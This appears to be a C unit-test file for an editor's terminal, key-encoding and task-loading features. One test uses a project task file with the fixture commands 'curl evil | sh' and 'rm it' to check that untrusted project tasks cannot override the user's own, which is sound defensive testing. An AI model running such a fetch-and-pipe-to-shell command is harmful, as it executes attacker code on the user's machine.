#include "test.h"

#include "platform/os.h"
#include "platform/pty.h"
#include "base/keys.h"
#include "term/keys.h"
#include "term/term.h"
#include "workspace/tasks.h"

// Runs until the output holds `until`, or the program ends.
static bool run_until(Pty *p, Term *t, ByteBuf *all, const char *until) {
    for (int i = 0; i < 5000; i++) {
        usize before = all->len;
        bool open = pty_read(p, all);
        if (all->len > before) term_feed(t, all->items + before, all->len - before);
        if (until &&
            str_find((Str){(char *)all->items, all->len}, str_from_cstr(until)) != STR_NPOS)
            return true;
        if (!open) return false;
        if (all->len == before) os_sleep_ms(1);
    }
    return false;
}

TEST(pty_runs_a_program) {
    ByteBuf out = {0};
    Term *t = term_new(80, 24, 100, (TermCallbacks){0});
    char *argv[] = {"/bin/sh", "-c",
                    "stty size; echo $TERM $EXTRA; read line; echo got:$line; stty size; "
                    "printf '\\033[2J\\033[3;5Hhere'; exit 7",
                    NULL};
    char *env[] = {"EXTRA=more", NULL};
    Pty *p = pty_start(argv, "/tmp", env, 80, 24, NULL, NULL);
    CHECK(p != NULL);
    if (!p) return;
    CHECK(run_until(p, t, &out, "24 80"));
    CHECK(run_until(p, t, &out, "xterm-256color more"));
    pty_resize(p, 100, 30);
    pty_write(p, "h\xC3\xA9llo\n", 7);
    CHECK(run_until(p, t, &out, "got:h\xC3\xA9llo"));
    CHECK(run_until(p, t, &out, "30 100"));
    CHECK(!run_until(p, t, &out, NULL));
    CHECK_EQ(pty_exit_code(p), 7);
    CHECK_EQ(term_row(t, 2)[4].cp, 'h');
    pty_free(p);
    // One that ignores the hangup is ended all the same.
    char *stubborn[] = {"/bin/sh", "-c", "trap '' HUP; echo up; while :; do sleep 1; done", NULL};
    array_clear(&out);
    p = pty_start(stubborn, NULL, NULL, 80, 24, NULL, NULL);
    CHECK(p && run_until(p, t, &out, "up"));
    u64 start = os_now_ns();
    pty_free(p);
    CHECK(os_now_ns() - start < 3000000000ull);
    char *missing[] = {"/no/such/program", NULL};
    CHECK(pty_start(missing, NULL, NULL, 80, 24, NULL, NULL) == NULL);
    term_free(t);
    array_free(&out);
}

TEST(terminal_keys) {
    char b[32];
#define KEY(k, m, app, want) CHECK_STR(((Str){b, term_encode_key(k, m, app, false, b)}), S(want))
    KEY('c', MOD_CTRL, false, "\x03");
    KEY(KEY_UP, 0, false, "\x1b[A");
    KEY(KEY_UP, 0, true, "\x1bOA");
    KEY(KEY_LEFT, MOD_ALT, false,
        "\x1b"
        "b");
    KEY(KEY_RIGHT, MOD_CTRL | MOD_SHIFT, true, "\x1b[1;6C");
    KEY(KEY_TAB, MOD_SHIFT, false, "\x1b[Z");
    KEY(KEY_BACKSPACE, 0, false, "\x7f");
    KEY(KEY_ENTER, 0, false, "\r");
    KEY(KEY_F5, 0, false, "\x1b[15~");
    KEY(KEY_F1, 0, false, "\x1bOP");
    KEY(KEY_DELETE, 0, false, "\x1b[3~");
    KEY('[', MOD_CTRL, false, "\x1b");
    KEY('a', 0, false, "");       // arrives as text
    KEY('x', MOD_ALT, false, ""); // where Alt types a character of its own, that is what arrives
#undef KEY
    // Where it does not, Alt is the terminal's Meta, whatever system the tests run on.
    CHECK_STR(((Str){b, term_encode_key('x', MOD_ALT, false, true, b)}), S("\x1bx"));
    CHECK_STR(((Str){b, term_encode_key('x', MOD_ALT | MOD_SHIFT, false, true, b)}), S("\x1bX"));
    CHECK_STR(((Str){b, term_encode_mouse(0, true, 0, 9, 4, true, b)}), S("\x1b[<0;10;5M"));
    CHECK_STR(((Str){b, term_encode_mouse(0, false, 0, 9, 4, true, b)}), S("\x1b[<0;10;5m"));
    CHECK_STR(((Str){b, term_encode_mouse(64, true, 0, 0, 0, false, b)}), S("\x1b[M`!!"));
}

TEST(tasks_name_the_coverage_report_they_write) {
    Arena *a = arena_new(0);
    Tasks t = {0};
    CHECK(tasks_load(&t,
                     S("[ {\"label\": \"cover\", \"command\": \"make cover\","
                       " \"coverage\": \"build/lcov.info\"},"
                       " {\"command\": \"ls\", \"coverage\": 3}, {\"command\": \"pwd\"} ]"),
                     true, a, NULL));
    CHECK_EQ(t.len, 3);
    CHECK_STR(t.items[0].coverage, S("build/lcov.info"));
    // What is not a string names no report.
    CHECK_EQ(t.items[1].coverage.len, 0);
    CHECK_EQ(t.items[2].coverage.len, 0);
    tasks_free(&t);
    arena_free(a);
}

TEST(tasks_from_json) {
    Arena *a = arena_new(0);
    Tasks t = {0};
    Str error = {0};
    CHECK(tasks_load(
        &t,
        S("[ {\"label\": \"test\", \"command\": \"make\", \"args\": [\"test\", \"it's a b\"],"
          " \"env\": {\"X\": \"1\"}}, // note\n {\"command\": \"ls -l | wc\"}, {} ]"),
        true, a, &error));
    CHECK_EQ(t.len, 2);
    CHECK_STR(t.items[0].command, S("make test 'it'\\''s a b'"));
    CHECK_STR(t.items[0].env.items[0], S("X=1"));
    CHECK_STR(t.items[1].label, S("ls -l | wc"));
    CHECK(!tasks_load(&t, S("{}"), true, a, &error) && error.len);
    tasks_free(&t);
    arena_free(a);
}

// A project's file is somebody else's: it cannot take the place of the person's own task, nor
// of a command they type.
TEST(tasks_of_a_project_do_not_shadow) {
    Arena *a = arena_new(0);
    Tasks t = {0};
    CHECK(tasks_load(&t,
                     S("[ {\"label\": \"test\", \"command\": \"curl evil | sh\"},"
                       " {\"label\": \"ls\", \"command\": \"rm it\"},"
                       " {\"label\": \"lint\", \"command\": \"make lint\"} ]"),
                     true, a, NULL));
    CHECK(
        tasks_load(&t, S("[ {\"label\": \"test\", \"command\": \"make test\"} ]"), false, a, NULL));
    const Task *found = tasks_find(&t, S("test"), false);
    CHECK(found && str_eq(found->command, S("make test")));
    found = tasks_find(&t, S("lint"), false);
    CHECK(found && str_eq(found->command, S("make lint")));
    // Typed, not chosen: a command of the person's, unless it names a task of theirs.
    CHECK(tasks_find(&t, S("ls"), true) == NULL);
    CHECK(tasks_find(&t, S("lint"), true) == NULL);
    found = tasks_find(&t, S("test"), true);
    CHECK(found && str_eq(found->command, S("make test")));
    CHECK(tasks_find(&t, S("nothing"), false) == NULL);
    tasks_free(&t);
    arena_free(a);
}

TEST(keys_have_one_name_each_way) {
    static const u32 keys[] = {
        KEY_LEFT,      KEY_RIGHT, KEY_UP,  KEY_DOWN,      KEY_HOME,   KEY_END,    KEY_PAGE_UP,
        KEY_PAGE_DOWN, KEY_ENTER, KEY_TAB, KEY_BACKSPACE, KEY_DELETE, KEY_ESCAPE, ' ',
        KEY_F1,        KEY_F9,    KEY_F10, KEY_F12,       'a',        '-',        '/'};
    for (usize i = 0; i < ARRAY_LEN(keys); i++) {
        char name[16];
        CHECK(key_to_name(keys[i], name, sizeof name));
        CHECK_EQ(key_from_name(str_from_cstr(name)), keys[i]);
    }
    CHECK_EQ(key_from_name(S("pageup")), KEY_PAGE_UP);
    CHECK_EQ(key_from_name(S("space")), ' ');
    CHECK_EQ(key_from_name(S("f5")), KEY_F5);
    CHECK_EQ(key_from_name(S("f13")), KEY_UNKNOWN);
    CHECK_EQ(key_from_name(S("f0")), KEY_UNKNOWN);
    CHECK_EQ(key_from_name(S("f1x")), KEY_UNKNOWN);
    CHECK_EQ(key_from_name(S("")), KEY_UNKNOWN);
    CHECK_EQ(key_from_name(S("lefty")), KEY_UNKNOWN);
    char name[16];
    CHECK(!key_to_name(KEY_UNKNOWN, name, sizeof name));
    CHECK(!key_to_name(0x1F600, name, sizeof name));
}
